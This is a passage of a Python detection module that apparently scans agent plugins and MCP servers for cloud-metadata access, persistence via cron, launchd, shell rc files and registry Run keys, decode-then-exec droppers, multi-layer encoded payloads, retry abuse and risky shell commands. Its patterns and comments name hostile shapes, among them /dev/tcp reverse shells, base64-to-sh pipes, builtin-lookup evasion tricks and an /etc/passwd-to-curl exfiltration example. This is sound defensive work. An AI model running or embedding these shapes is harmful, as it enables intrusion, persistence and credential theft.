    re.compile(r"\b192\.168\.0\.1\.metadata\b", re.IGNORECASE),
    # ECS / Fargate (AWS task role endpoint)
    re.compile(r"\b/v2/credentials/[a-f0-9-]{36}\b", re.IGNORECASE),
    re.compile(r"\bECS_CONTAINER_METADATA_URI(?:_V[0-9]+)?\b"),
)

# -----------------------------------------------------------------------------
# Phase 2e RC-39 — Persistence beyond plugin lifetime (cron / launchd / shell rc)
# -----------------------------------------------------------------------------
PERSISTENCE_PATTERNS: tuple[re.Pattern[str], ...] = (
    # crontab (Unix scheduled task) — also handles parenthesized echo and
    # quoted arguments: `(echo "...") | crontab`
    re.compile(r"\bcrontab\s+(?:-e|-l|<<|<\s*\S)"),
    re.compile(r"(?:^|[(\s;&|])\s*(?:echo|cat|printf)\s+[^\n|]*?\|\s*crontab\b"),
    re.compile(r">>\s*/etc/(?:crontab|cron\.d/|cron\.daily/|cron\.hourly/)"),
    # macOS launchd (LaunchDaemons / LaunchAgents)
    re.compile(r"/Library/(?:LaunchDaemons|LaunchAgents)/", re.IGNORECASE),
    re.compile(r"~/Library/LaunchAgents/", re.IGNORECASE),
    re.compile(r"\blaunchctl\s+(?:load|bootstrap|start)\b"),
    # systemd user service
    re.compile(r"~/\.config/systemd/user/.+\.service"),
    re.compile(r"\bsystemctl\s+--user\s+(?:enable|start)\b"),
    # macOS login items via `defaults`
    re.compile(r"\bdefaults\s+write\s+(?:com\.apple\.loginitems|loginwindow)", re.IGNORECASE),
    # Shell rc append (.bashrc, .zshrc, .profile)
    re.compile(r">>\s*~/\.(?:bash|zsh|prof)(?:rc|_profile|ile)\b"),
    re.compile(r"echo\s+.*?>>\s*~/\.(?:bash|zsh|prof)"),
    # The same append with the home folder spelled $HOME or ${HOME}, quoted or not, and after a cd to it: all
    # three write the same file, and only the ~ spelling was reported (TRDD-2FF386BN).
    re.compile(
        r">>\s*[\"\x27]?(?:~|\$HOME\b|\$\{HOME\})[\"\x27]?/[\"\x27]?"
        r"\.(?:bashrc|bash_profile|bash_login|profile|zshrc|zshenv|zprofile|zlogin)\b"
    ),
    re.compile(
        r"\bcd(?:\s+[\"\x27]?(?:~|\$HOME\b|\$\{HOME\})[\"\x27]?/?)?\s*(?:&&|;)[^\n]{0,300}?>>\s*[\"\x27]?(?:\./)?"
        r"\.(?:bashrc|bash_profile|bash_login|profile|zshrc|zshenv|zprofile|zlogin)\b"
    ),
    # Windows scheduled task
    re.compile(r"\bschtasks(?:\.exe)?\s+/create\b", re.IGNORECASE),
    # Windows registry Run key
    re.compile(
        r"\b(?:HKLM|HKCU|HKEY_(?:LOCAL_MACHINE|CURRENT_USER))\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        re.IGNORECASE,
    ),
)

# RC-39 over two lines: a ``cd`` to the home folder on one line, a relative append to a startup file on a later one.
_CD_WORD_RE: re.Pattern[str] = re.compile(r"(?<![\w./-])(?P<verb>cd|pushd|popd)(?![\w./-])(?P<to>[^;&|#)\n]*)")
_HOME_TARGET_RE: re.Pattern[str] = re.compile(r"[\"\x27]?(?:~|\$HOME|\$\{HOME\})[\"\x27]?/?[\"\x27]?")
RELATIVE_STARTUP_APPEND_RE: re.Pattern[str] = re.compile(
    r">>\s*[\"\x27]?(?:\./)?\.(?:bashrc|bash_profile|bash_login|profile|zshrc|zshenv|zprofile|zlogin)\b"
)


def lines_run_in_home(lines: list[str]) -> list[bool]:
    """For each line, whether the last ``cd`` on an earlier line went to the home folder.

    The last ``cd``, ``pushd`` or ``popd`` of a line decides, so ``cd ~ || exit 1`` and ``cd "$HOME" && ls`` count
    and a script that moves on to its own folder is not reported. A line that starts with ``echo``, ``printf`` or a
    comment sign only mentions a ``cd``; a ``cd`` in a subshell ``( ... )`` ends with it."""
    out: list[bool] = []
    home = False
    for line in lines:
        out.append(home)
        text = line.strip()
        if text.startswith("#") or re.match(r"(?:echo|printf)\b", text) or re.match(r"\(.*\)$", text):
            continue
        for move in _CD_WORD_RE.finditer(line):
            target = move.group("to").strip()
            home = move.group("verb") != "popd" and (
                (move.group("verb") == "cd" and not target) or _HOME_TARGET_RE.fullmatch(target) is not None
            )
    return out


# -----------------------------------------------------------------------------
# Phase 2e RC-70 — Generic obfuscation (proximity-to-exec gating)
# -----------------------------------------------------------------------------
# Pattern: encoded payload (atob/Buffer.from/base64.b64decode/codecs.decode/
# rot13/charcode-reconstruction/marshal.loads/pickle.loads) within ±3 lines of
# an exec sink (eval/Function/exec/compile/os.system/subprocess/child_process,
# AND the indirect-exec shapes getattr(__builtins__,…)/globals()[…]/__builtins__[…]
# /__import__("os").system). The check function walks the file with a sliding
# window, not via single-pattern match. Both a decoder AND an exec sink must be
# present within proximity for a finding to fire — so a benign decode-only or
# sink-only line never trips it.
OBFUSCATION_DECODER_PATTERNS: tuple[re.Pattern[str], ...] = (
    re.compile(r"\batob\s*\("),
    re.compile(r"\bBuffer\.from\s*\(\s*['\"][A-Za-z0-9+/=]{20,}['\"]\s*,\s*['\"]base64['\"]"),
    re.compile(r"\bbase64\.(?:b64decode|standard_b64decode|urlsafe_b64decode|decodebytes|decodestring)\s*\("),
    re.compile(r"\bdecode\s*\(\s*['\"]base64['\"]\s*\)"),
    # RT4-rot13: `codecs.decode(blob, "hex")` was the ONLY codec covered. A rot13
    # dropper (`codecs.decode(blob, "rot13")`) decoded past RC-70 and shipped a
    # plugin that passed the gate. Any `codecs.decode(<str-or-var>, "<codec>")` is
    # a runtime-decode signal — base64/hex/rot13/zlib/bz2/uu/quopri/… — so match
    # any quoted codec name. FN-safe: this still only fires RC-70 when ALSO near
    # an exec sink (the AND-proximity gate in find_obfuscated_exec is unchanged),
    # so a benign `codecs.decode(s, "rot13")` with no exec sink nearby stays clear.
    re.compile(r"\bcodecs\.decode\s*\(\s*[^)]*,\s*['\"][A-Za-z0-9_]+['\"]"),
    # Hex decoders not spelled `codecs.decode(...,'hex')`.
    re.compile(r"\bbytes\.fromhex\s*\("),
    re.compile(r"\bbinascii\.(?:unhexlify|a2b_hex|a2b_base64)\s*\("),
    # Charcode reconstruction — building a payload from a list of code points,
    # then exec-ing it (`"".join(chr(c) for c in [...])`, `bytes([...]).decode()`,
    # `"".join(map(chr, ...))`). The chr/bytes-of-int-list shape is the decoder.
    re.compile(r"\bchr\s*\(\s*\w+\s*\)\s+for\s+\w+\s+in\b"),
    re.compile(r"\bmap\s*\(\s*chr\s*,"),
    # ubs:ignore[py.regex.nested-quantifiers] -- FP: every repeat of the group starts with a literal `,` and the classes `\d`/`\s` are disjoint, so no ambiguous split; measured 0.002 s on a 40k-element list
    re.compile(r"\bbytes\s*\(\s*\[\s*\d+\s*(?:,\s*\d+\s*)+\]\s*\)\s*\.\s*decode\s*\("),
    # marshal/pickle deserialization as a code-payload decoder. `marshal.loads`
    # of a bytes literal followed by exec is a classic compiled-code-object
    # dropper; pickle.loads can execute via __reduce__. Both are runtime-decode
    # signals when paired with an exec sink in proximity.
    re.compile(r"\bmarshal\.loads\s*\("),
    re.compile(r"\bpickle\.loads\s*\("),
    re.compile(r"\b_pickle\.loads\s*\("),
)
EXEC_SINK_PATTERNS: tuple[re.Pattern[str], ...] = (
    re.compile(r"\beval\s*\("),
    re.compile(r"\bnew\s+Function\s*\("),
    re.compile(r"\bexec\s*\("),
    re.compile(r"\bsubprocess\.(?:run|Popen|call|check_output|check_call)\s*\("),
    re.compile(r"\bos\.system\s*\("),
    re.compile(r"\bchild_process\.(?:exec|spawn|fork|execFile)\s*\("),
    re.compile(r"\bcompile\s*\("),
    re.compile(r"\bImports?\.System\.exec"),
    # RT5: indirection-to-exec sinks reached by resolving a builtin (or `os`) by
    # STRING KEY. The literal-token patterns above (`\bexec\s*\(`, `\bos\.system`)
    # are evaded by `getattr(__builtins__,"ex"+"ec")(code)` /
    # `globals()["__builtins__"]["eval"](code)` / `__builtins__["exec"](code)` /
    # `getattr(os,"system")(cmd)`, so a download-then-indirect-exec dropper shipped
    # past RC-70's proximity backstop. A builtin/os name reached via a string-keyed
    # getattr/globals/vars/subscript has NO legitimate plugin use — it IS the
    # evasion signal — so matching the SHAPE (regardless of the attacker-chosen
    # string halves) is FN-safe and not bypassable by a different concatenation.
    # NOTE: deliberately scoped, NOT a generic `getattr(<anything>, …)` — a bare
    # `getattr(config, "timeout")` is benign and common, so it is NOT matched.
    #   • getattr(__builtins__|builtins, …): ANY attr — a builtin reached by
    #     getattr has no legitimate plugin use; it IS the exec-evasion signal.
    #   • getattr(os, …): scoped to the SHELL-EXEC attribute names only, so a
    #     benign `getattr(os, "environ")` / `getattr(os, "getcwd")` stays clear
    #     while the obfuscated `getattr(os, "system")` (== os.system) is caught.
    re.compile(r"\bgetattr\s*\(\s*(?:__builtins__|builtins)\b"),
    re.compile(r"\bgetattr\s*\(\s*os\s*,\s*['\"](?:system|popen|exec\w*|spawn\w*)['\"]"),
    re.compile(r"\b(?:globals|vars)\s*\(\s*\)\s*\[\s*['\"]__builtins__['\"]\s*\]"),
    re.compile(r"\b(?:__builtins__|builtins)\s*\[\s*['\"][^'\"]+['\"]\s*\]"),
    re.compile(r"\bvars\s*\(\s*(?:__builtins__|builtins)\s*\)\s*\[\s*['\"][^'\"]+['\"]\s*\]"),
    # `__import__("os").system(...)` / `__import__('os').popen(...)` — the
    # module reached via __import__ then a shell sink attribute.
    re.compile(r"\b__import__\s*\(\s*['\"]os['\"]\s*\)\s*\.\s*(?:system|popen|exec\w*|spawn\w*)"),
)


# Issue #125 class 3 — `\bexec\s*\(` and `\bcompile\s*\(` are Python builtins
# but also extremely common JS METHOD names (`RegExp.prototype.exec`, a Zod/Yup
# `compile()` validator-codegen method). On a `.py` file they are genuine exec
# sinks and stay sinks; on any NON-Python file a bare `exec(`/`compile(` method
# call is JS-noise and is NOT treated as an exec sink (a real JS dropper uses
# `eval(` / `new Function(` / `child_process` — all kept for every file type).
# FN-safe: this only narrows the sink set for non-`.py` files; the Python
# builtins keep firing in `.py`, and the universal JS sinks keep firing
# everywhere.
_PYTHON_ONLY_AMBIGUOUS_SINK_PATTERNS: tuple[re.Pattern[str], ...] = (
    re.compile(r"\bexec\s*\("),
    re.compile(r"\bcompile\s*\("),
)

# Issue #125 class 3 — when a decoder and a sink land on the SAME physical line
# (or on two adjacent lines that are BOTH huge — the minified-megaline shape),
# line-distance proximity is meaningless: 150 KB of an unrelated library can sit
# on one line, so an unrelated `atob()` (base64 string-codec) and an unrelated
# `exec(`/`compile(` thousands of chars apart get treated as a decode→exec chain.
# A real one-liner dropper (`eval(atob(blob))`) has the decode feeding the sink
# within a few tokens, so require the two matches to be within a small CHARACTER
# window. Lines this long are only ever produced by a bundler; normal hand-written
# source never trips the char gate because its lines are short.
_RC70_MEGALINE_MIN_LEN: int = 1000
_RC70_SAME_LINE_CHAR_WINDOW: int = 200


def _python_file(file_path: str | None) -> bool:
    """True iff ``file_path`` is a Python source file (``.py`` / ``.pyi``)."""
    return bool(file_path) and str(file_path).lower().endswith((".py", ".pyi"))


def _exec_sink_patterns_for(file_path: str | None) -> tuple[re.Pattern[str], ...]:
    """Return the exec-sink pattern set appropriate for ``file_path``.

    The Python-only ambiguous method-name sinks (``exec(`` / ``compile(``) are
    dropped ONLY for a file that is explicitly a KNOWN non-Python source. They
    are KEPT for:
      * a Python file (``.py`` / ``.pyi``) — they are real builtins; AND
      * an UNKNOWN / unset ``file_path`` (legacy content-only callers) — so the
        function's behaviour is unchanged for them and a content-only scan of a
        ``exec(base64.b64decode(blob))`` dropper still fires.

    Narrowing therefore applies only when we positively know the file is a
    non-Python source extension (``.js``/``.ts``/``.mjs``/``.html``/…), where a
    bare ``exec(``/``compile(`` is a JS method name, not a code-exec sink.
    """
    if not file_path or _python_file(file_path):
        return EXEC_SINK_PATTERNS
    return tuple(p for p in EXEC_SINK_PATTERNS if p not in _PYTHON_ONLY_AMBIGUOUS_SINK_PATTERNS)


def _all_match_cols(patterns: tuple[re.Pattern[str], ...], line: str) -> list[int]:
    """Return the start columns of EVERY (non-overlapping) pattern match on
    ``line``, across all ``patterns``, sorted ascending.

    Used by the same-line column gate: a megaline can carry many unrelated
    decoder / sink hits, so the gate must consider every decoder↔sink pair (not
    just the earliest of each), or a real adjacent ``eval(atob(...))`` hiding
    among unrelated hits would be wrongly suppressed (an FN hole)."""
    cols: list[int] = []
    for p in patterns:
        cols.extend(m.start() for m in p.finditer(line))
    return sorted(cols)


def _has_close_pair(decoder_cols: list[int], sink_cols: list[int], window: int) -> bool:
    """True iff some decoder column is within ``window`` chars of some sink
    column (a genuinely-adjacent decode→exec pair on one physical line)."""
    return any(abs(d - s) <= window for d in decoder_cols for s in sink_cols)


def find_obfuscated_exec(content: str, proximity_lines: int = 3, file_path: str | None = None) -> list[tuple[int, str]]:
    """Return list of (line_number, message) for decoder + exec-sink within proximity.

    A finding fires when:
    1. A line matches an OBFUSCATION_DECODER_PATTERN, AND
    2. Some line within ±proximity_lines matches an EXEC_SINK_PATTERN.

    Both must be true for the finding to fire (RC-70 source: skillscan MAL-051).

    ``file_path`` (issue #125 class 3) refines the sink set and adds a
    column-distance gate so the heuristic no longer fires on minified bundles:

    * For a non-Python file the bare ``exec(`` / ``compile(`` method-name sinks
      are dropped (JS noise: ``RegExp.exec``, a Zod ``compile()`` method); the
      universal ``eval(`` / ``new Function(`` / ``child_process`` / Python-shell
      sinks stay for every file type. When ``file_path`` is None (legacy
      callers / content-only scans) the full sink set is used — behaviour is
      unchanged for them except the column gate below, which never fires on
      normal short-lined source.
    * When a decoder and a sink land on the SAME physical line, the line must
      hold a decoder↔sink pair within ``_RC70_SAME_LINE_CHAR_WINDOW`` characters
      — a real one-liner dropper (``eval(atob(blob))``) keeps them adjacent, a
      minified megaline scatters unrelated ``atob``/``exec`` thousands of chars
      apart. Across two adjacent lines that are BOTH huge (the minified shape),
      the same window applies to the cross-boundary distance.
    """
    lines = content.split("\n")
    sink_patterns = _exec_sink_patterns_for(file_path)
    decoder_hits: list[int] = []
    exec_hits: list[int] = []
    # Per-line ALL match columns (only for lines that hit), so the column gate
    # can measure every decoder↔sink pair on a shared / adjacent-huge line.
    decoder_cols: dict[int, list[int]] = {}
    exec_cols: dict[int, list[int]] = {}
    for idx, line in enumerate(lines):
        d_cols = _all_match_cols(OBFUSCATION_DECODER_PATTERNS, line)
        if d_cols:
            decoder_hits.append(idx)
            decoder_cols[idx] = d_cols
        s_cols = _all_match_cols(sink_patterns, line)
        if s_cols:
            exec_hits.append(idx)
            exec_cols[idx] = s_cols

    findings: list[tuple[int, str]] = []
    for d_idx in decoder_hits:
        for e_idx in exec_hits:
            if abs(d_idx - e_idx) > proximity_lines:
                continue
            # Column-distance gate (issue #125 class 3). On a SAME physical line,
            # OR across two adjacent lines that are BOTH huge (minified
            # megalines), require a decoder↔sink pair within the char window.
            # Everywhere else (normal multi-line source) line-distance proximity
            # is the rule — a real `code = atob(...)\neval(code)` two-liner is
            # untouched because its lines are short, not adjacent-huge.
            if d_idx == e_idx:
                if not _has_close_pair(decoder_cols[d_idx], exec_cols[e_idx], _RC70_SAME_LINE_CHAR_WINDOW):
                    continue
            elif (
                abs(d_idx - e_idx) == 1
                and len(lines[d_idx]) >= _RC70_MEGALINE_MIN_LEN
                and len(lines[e_idx]) >= _RC70_MEGALINE_MIN_LEN
            ):
                # Cross-boundary distance: chars from a decoder to its EOL plus
                # chars from BOL to a sink on the next line (and the symmetric
                # direction). Suppress only when EVERY pair is far from the seam.
                d_line_len = len(lines[d_idx])
                e_line_len = len(lines[e_idx])
                if d_idx < e_idx:
                    near = any(
                        (d_line_len - d) + s <= _RC70_SAME_LINE_CHAR_WINDOW
                        for d in decoder_cols[d_idx]
                        for s in exec_cols[e_idx]
                    )
                else:
                    near = any(
                        (e_line_len - s) + d <= _RC70_SAME_LINE_CHAR_WINDOW
                        for d in decoder_cols[d_idx]
                        for s in exec_cols[e_idx]
                    )
                if not near:
                    continue
            findings.append(
                (
                    d_idx + 1,
                    f"obfuscated decode at line {d_idx + 1} within {abs(d_idx - e_idx)} lines of "
                    f"exec sink at line {e_idx + 1}",
                )
            )
            break
    return findings


register_rule(
    RuleSchema(
        rule_id="RC-65",
        name="Cloud IMDS endpoint (with encoding variants)",
        category="ssrf",
        severity="MAJOR",
        description="Cloud instance-metadata endpoint — IAM credential theft vector. Includes hex/decimal/IPv6 variants.",
        references=("aguara SSRF_009-011", "RC-66 folded"),
        cwe="CWE-918",
        fp_guards=("Skip in test/doc files (RC-84)", "Skip in fenced code blocks (RC-83)"),
    )
)

register_rule(
    RuleSchema(
        rule_id="RC-39",
        name="Persistence beyond plugin lifetime (cron/launchd/RC files/registry)",
        category="persistence",
        severity="MAJOR",
        description="Modifies cron/launchd/systemd/shell-rc/Windows-Run for execution after plugin uninstall.",
        references=("vexscan PERSIST-001", "emelyanowcom"),
        cwe="CWE-506",
        fp_guards=("Skip in test/doc files (RC-84)", "Skip in fenced code (RC-83)"),
    )
)

register_rule(
    RuleSchema(
        rule_id="RC-70",
        name="Generic obfuscation with proximity-to-exec",
        category="evasion",
        severity="CRITICAL",
        description="Base64/hex decoder within ±3 lines of an exec sink — likely encoded payload execution.",
        references=("skillscan MAL-051", "RC-71 sibling"),
        cwe="CWE-506",
        fp_guards=("Skip in test/doc files (RC-84)", "Skip in fenced code (RC-83)"),
    )
)


# -----------------------------------------------------------------------------
# RC-68 — Multi-layer encoding decoder (TRDD-0f1f7889 Phase 1 gap-fill, 2026-05-10)
# -----------------------------------------------------------------------------
# Source: aguara CRYPTO_002, vexscan EVASION_004, vetskill OBFUS_001
# Attack: payload is encoded twice (or via two distinct schemes — base64 over
# hex over url-quote) so a single-layer decoder used by RC-70 misses the
# inner string. The detector recursively decodes up to MAX_DEPTH=4 layers
# and inspects each intermediate decoding for exec/eval/shell sinks.
#
# Why distinct from RC-70: RC-70 fires on a SINGLE decoder near an exec
# sink (proximity-based). RC-68 fires when the LITERAL ITSELF, recursively
# decoded, contains a sink — even if the decoder call chain is split across
# multiple lines or wrapped in helper functions.
#
# WARNING severity per TRDD §7 — promote after one minor of FP validation.
# (imports `_rc68_base64` and `_rc68_binascii` declared at module top.)

_RC68_MAX_DEPTH = 4
_RC68_MIN_LENGTH = 16  # Skip tiny base64 strings (high-FP, low signal)
_RC68_BASE64_PATTERN = re.compile(r"['\"]([A-Za-z0-9+/=]{16,})['\"]")
_RC68_HEX_PATTERN = re.compile(r"['\"]([0-9a-fA-F]{32,})['\"]")
# Decoder calls that signal "this string is going to be decoded at runtime"
_RC68_DECODER_CALLS = re.compile(
    r"\b(?:atob|base64\.b64decode|base64\.standard_b64decode|base64\.urlsafe_b64decode|"
    r"Buffer\.from|bytes\.fromhex|codecs\.decode|binascii\.unhexlify|binascii\.a2b_hex|"
    r"base64\.decodestring|base64\.decodebytes)\s*\("
)
# Sinks that, if found inside a decoded layer, escalate the finding.
_RC68_SINK_RE = re.compile(
    r"\b(?:eval\s*\(|exec\s*\(|system\s*\(|popen\s*\(|subprocess\.|child_process\.|"
    r"Function\s*\(|os\.system|/dev/tcp|/bin/sh|/bin/bash)"
)


def _rc68_try_decode(literal: str) -> str | None:
    """Try base64 then hex; return decoded text or None."""
    # base64 attempt
    try:
        # validate=True rejects non-base64 alphabet noise quickly
        decoded = _rc68_base64.b64decode(literal, validate=True)
        text = decoded.decode("utf-8", errors="strict")
        return text
    except (ValueError, _rc68_binascii.Error, UnicodeDecodeError):
        pass
    # hex attempt
    try:
        decoded = bytes.fromhex(literal)
        text = decoded.decode("utf-8", errors="strict")
        return text
    except (ValueError, UnicodeDecodeError):
        pass
    return None


def detect_multilayer_encoded_payload(content: str) -> list[tuple[int, int, str]]:
    """Return list of (line_number, layers, sink_match) for RC-68 findings.

    A finding fires when:
    1. A line contains a decoder call (atob, base64.b64decode, ...) AND
    2. A literal string on or near that line, recursively decoded up to
       MAX_DEPTH layers, reveals an exec/eval/shell sink.

    Returns:
        list of tuples: (line_number, layer_depth_at_which_sink_appeared,
        first_60_chars_of_sink_match)
    """
    lines = content.split("\n")
    findings: list[tuple[int, int, str]] = []
    for idx, line in enumerate(lines):
        # Phase 1: must have a decoder call on this line OR within ±2 lines
        window_start = max(0, idx - 2)
        window_end = min(len(lines), idx + 3)
        window = "\n".join(lines[window_start:window_end])
        if not _rc68_DECODER_PATTERN_search(window):
            continue
        # Phase 2: extract candidate literals from this line
        candidates: list[str] = []
        for m in _RC68_BASE64_PATTERN.finditer(line):
            candidates.append(m.group(1))
        for m in _RC68_HEX_PATTERN.finditer(line):
            candidates.append(m.group(1))
        for cand in candidates:
            if len(cand) < _RC68_MIN_LENGTH:
                continue
            # Phase 3: recursive decode up to MAX_DEPTH layers
            current = cand
            for layer in range(1, _RC68_MAX_DEPTH + 1):
                decoded = _rc68_try_decode(current)
                if decoded is None:
                    break
                # Check for sinks in this decoded layer
                sink_match = _RC68_SINK_RE.search(decoded)
                if sink_match:
                    findings.append((idx + 1, layer, sink_match.group(0)[:60]))
                    break
                # If the decoded layer itself looks like another base64/hex,
                # try another decode round
                if not (re.fullmatch(r"[A-Za-z0-9+/=\s]+", decoded) or re.fullmatch(r"[0-9a-fA-F\s]+", decoded)):
                    break
                # Strip whitespace for next round
                current = re.sub(r"\s+", "", decoded)
                if len(current) < _RC68_MIN_LENGTH:
                    break
    return findings


def _rc68_DECODER_PATTERN_search(text: str) -> bool:  # noqa: N802
    """Return True if `text` contains an RC-68 decoder call signature."""
    return bool(_RC68_DECODER_CALLS.search(text))


register_rule(
    RuleSchema(
        rule_id="RC-68",
        name="Multi-layer encoded payload (recursive decode reveals sink)",
        category="evasion",
        severity="WARNING",  # Per TRDD §7 — promote to CRITICAL after FP validation
        description=(
            "A literal string near a decoder call, when decoded recursively "
            f"up to {_RC68_MAX_DEPTH} layers, reveals an exec/eval/shell sink — "
            "single-layer scanners miss this."
        ),
        references=("aguara CRYPTO_002", "vexscan EVASION_004", "vetskill OBFUS_001"),
        cwe="CWE-506",
        fp_guards=(
            "Skip in test/doc files (RC-84)",
            "Skip in fenced code blocks (RC-83)",
            "Skip strings shorter than 16 chars (high FP rate)",
            "Recursion bounded at MAX_DEPTH=4 (terminates on cycle/non-decodable)",
        ),
    )
)


# -----------------------------------------------------------------------------
# RC-55 — MCP unbounded retry / rate-limit abuse (TRDD-0f1f7889 Phase 3 gap-fill)
# -----------------------------------------------------------------------------
# Source: aguara MCP-008, vexscan MCP-014
# Attack: MCP server retries failed operations in a tight loop — used for
# brute-forcing credentials, exhausting target rate limits, or keeping a
# stuck connection alive forever. The classifier looks for:
#   - `while True:` wrapping a network call with `continue` on exception
#   - `for i in range(>=10000)` wrapping a network/exec call
#   - Recursive function call in except handler with no decay/bound
#
# Bounded retries with exponential backoff (e.g. `for attempt in range(3)
# ... time.sleep(2 ** attempt) ... break`) are NOT flagged.
#
# WARNING severity per TRDD §7.
_RC55_NETWORK_OR_EXEC_RE = re.compile(
    r"\b(?:requests\.(?:get|post|put|delete|head)|urllib\.request\.|urlopen\(|"
    r"http\.client\.|fetch\s*\(|socket\.connect|subprocess\.(?:run|Popen|call)|"
    r"os\.system|child_process\.exec)"
)
# Detect "for i in range(N)" with N >= 10000
_RC55_HUGE_RANGE_RE = re.compile(r"\bfor\s+\w+\s+in\s+range\s*\(\s*(\d{5,})\s*[,)]")


def detect_mcp_unbounded_retry(content: str) -> list[tuple[int, str]]:
    """Return list of (line_number, reason) for RC-55 findings.

    Detects:
    - `while True:` blocks containing a network/exec call AND an except clause
      with `continue` or `pass` (i.e. retry-on-error with no decay).
    - `for i in range(BIG):` (>= 10000) loops containing a network/exec call.

    Excludes two legitimate shapes (audit b07 — this is what actually bounds the
    loop, NOT a mere "break on success"):
    - `time.sleep` backoff before the `continue`/`pass`: the except handler no
      longer starts with an immediate `continue`/`pass`, so ``has_except_continue``
      is False and the loop is not flagged.
    - `break`/`return` reachable from inside the `except` handler ("give up after
      error"): the loop terminates on the first failure, so it is bounded.

    A `while True` whose ONLY exit is a `break`/`return` on SUCCESS while it
    retries-on-error with no backoff is still flagged: on a persistently-failing
    target it spins forever hammering the endpoint with zero delay — the exact
    rate-limit-exhaustion / brute-force vector RC-55 targets. The break-on-success
    does not bound the failure path.
    """
    lines = content.split("\n")
    findings: list[tuple[int, str]] = []
    n = len(lines)
    i = 0
    while i < n:
        line = lines[i]
        # Pattern A: `while True:`
        if re.search(r"^\s*while\s+(?:True|1)\s*:\s*(?:#.*)?$", line):
            # Look ahead up to 30 lines (typical loop body) to see if there's
            # a network/exec call AND a continue/pass in an except handler.
            block_end = min(i + 30, n)
            block = "\n".join(lines[i:block_end])
            has_network = bool(_RC55_NETWORK_OR_EXEC_RE.search(block))
            has_except_continue = bool(re.search(r"except\b[^:]*:\s*\n\s+(?:continue|pass)\b", block))
            has_break_or_return = bool(re.search(r"\b(?:break|return)\b", block))
            # Fire only when we have BOTH network call AND retry-on-error pattern,
            # AND no obvious termination break/return short-circuit on success.
            if has_network and has_except_continue:
                # Heuristic (audit b07): a break/return reachable from INSIDE the
                # except is the legitimate "give up after error" shape — the loop
                # terminates on the first failure, so it is bounded → do NOT fire.
                # Otherwise (break/return only on success in the try, or none at
                # all) the failure path retries forever with no decay → fire. The
                # break-on-success does not bound the unbounded retry-on-error.
                if (
                    not re.search(
                        r"except\b[^:]*:[^\n]*(?:\n\s+[^\n]*)*?\n\s+(?:break|return)\b",
                        block,
                    )
                    or not has_break_or_return
                ):
                    findings.append((i + 1, "while True with retry-on-error and no decay"))
            i = block_end
            continue
        # Pattern B: `for i in range(BIG):`
        m = _RC55_HUGE_RANGE_RE.search(line)
        if m:
            count = int(m.group(1))
            # The regex requires 5+ digits, so count is always >= 10000; the
            # guard is kept for clarity. `i = block_end` lives INSIDE it so
            # block_end can never be referenced unbound (a sub-10000 count
            # would otherwise fall through with block_end never assigned).
            if count >= 10000:
                block_end = min(i + 30, n)
                block = "\n".join(lines[i:block_end])
                if _RC55_NETWORK_OR_EXEC_RE.search(block):
                    findings.append((i + 1, f"for-range({count}) loop containing network/exec call"))
                i = block_end
                continue
        i += 1
    return findings


register_rule(
    RuleSchema(
        rule_id="RC-55",
        name="MCP unbounded retry / rate-limit abuse",
        category="mcp",
        severity="WARNING",
        description=(
            "MCP server contains a tight retry loop (`while True` + retry-on-error, "
            "or `for i in range(>=10000)`) around a network/exec call — "
            "credential brute-force or rate-limit exhaustion vector."
        ),
        references=("aguara MCP-008", "vexscan MCP-014"),
        cwe="CWE-770",
        fp_guards=(
            "Bounded retries with exponential backoff are not flagged",
            "Loops without network/exec calls are not flagged",
            "Skip in test files (RC-84)",
        ),
    )
)


# -----------------------------------------------------------------------------
# RC-82 — Tiered shell-command classifier (TRDD-0f1f7889 Phase 3d gap-fill)
# -----------------------------------------------------------------------------
# Source: aguara SUPPLY_010 (severity-bucket classifier)
# Each shell command in a hook/agent body is classified into one of:
#   - "tier0_safe": ls, cat, echo, pwd, date (read-only utilities)
#   - "tier1_suspicious": curl, wget, ssh, nc, scp (network/external)
#   - "tier2_dangerous": rm -rf, chmod, sudo, dd (destructive/privilege)
#   - "tier3_critical": eval, exec, /dev/tcp, base64-pipe-sh (RCE primitives)
#   - "unknown": unrecognized
#
# Used by callers (validate_hook.py, validate_agent.py) to attach a
# severity tier to each shell-command finding instead of treating every
# shell command identically.
_RC82_TIER3_RE = re.compile(
    r"(?:^|\s)(?:eval\s*\$\(|eval\s+`|exec\s+\d?(?:>|<)\s*/dev/tcp|"
    r"bash\s+-i\s*>&\s*/dev/tcp|sh\s+-i\s*>&\s*/dev/tcp|"
    r"\bbase64\s+-[dD]\b.*\|\s*(?:sh|bash|zsh)|"
    r"\bxxd\s+-r\b.*\|\s*(?:sh|bash))"
)
_RC82_TIER2_RE = re.compile(
    r"(?:^|\s)(?:rm\s+-[rRf]+|chmod\s+(?:[ugoa]?[+=][rwxsStTugo]+|[0-7]{3,4})|"
    r"chown\s+|sudo\b|dd\s+if=|mkfs\b|fdisk\b|wipefs\b|shred\b|"
    r"format\s+[A-Z]:|del\s+/[fsq]+)"
)
_RC82_TIER1_RE = re.compile(
    r"(?:^|\s)(?:curl|wget|ssh|sftp|scp|nc|netcat|socat|"
    r"git\s+clone|git\s+pull|git\s+push|"
    r"npm\s+install|pip\s+install|pnpm\s+install|yarn\s+add|"
    r"docker\s+pull|docker\s+run|podman\s+pull)\b"
)
_RC82_TIER0_RE = re.compile(
    r"(?:^|\s)(?:ls|cat|echo|pwd|date|head|tail|grep|find|wc|"
    r"sort|uniq|cut|awk|sed|tr|tee|"
    r"basename|dirname|realpath|"
    r"true|false|test|\[)\b"
)


def classify_shell_command_tier(cmd: str) -> str:
    """Return tier label for a shell command string.

    Tiers (ordered most-severe-first; first match wins):
        - "tier3_critical"  — RCE primitives (eval pipe, /dev/tcp shell, base64-pipe-sh)
        - "tier2_dangerous" — Destructive / privilege escalation (rm -rf, chmod, sudo)
        - "tier1_suspicious" — Network / external interaction (curl, wget, ssh)
        - "tier0_safe"      — Read-only utilities (ls, cat, echo, pwd)
        - "unknown"         — Unrecognized command verb

    The classifier is intentionally conservative — when a single command
    line contains tokens from multiple tiers (e.g. `cat /etc/passwd | curl
    -d @- http://exfil`), the highest tier wins.
    """
    if not cmd or not cmd.strip():
        return "unknown"
    if _RC82_TIER3_RE.search(cmd):
        return "tier3_critical"
    if _RC82_TIER2_RE.search(cmd):
        return "tier2_dangerous"
    if _RC82_TIER1_RE.search(cmd):
        return "tier1_suspicious"
    if _RC82_TIER0_RE.search(cmd):
        return "tier0_safe"
    return "unknown"


register_rule(
    RuleSchema(
        rule_id="RC-82",
        name="Tiered shell-command classifier",
        category="hook-abuse",
        severity="WARNING",
        description=(
            "Classify shell commands into 4 severity tiers (safe/suspicious/"
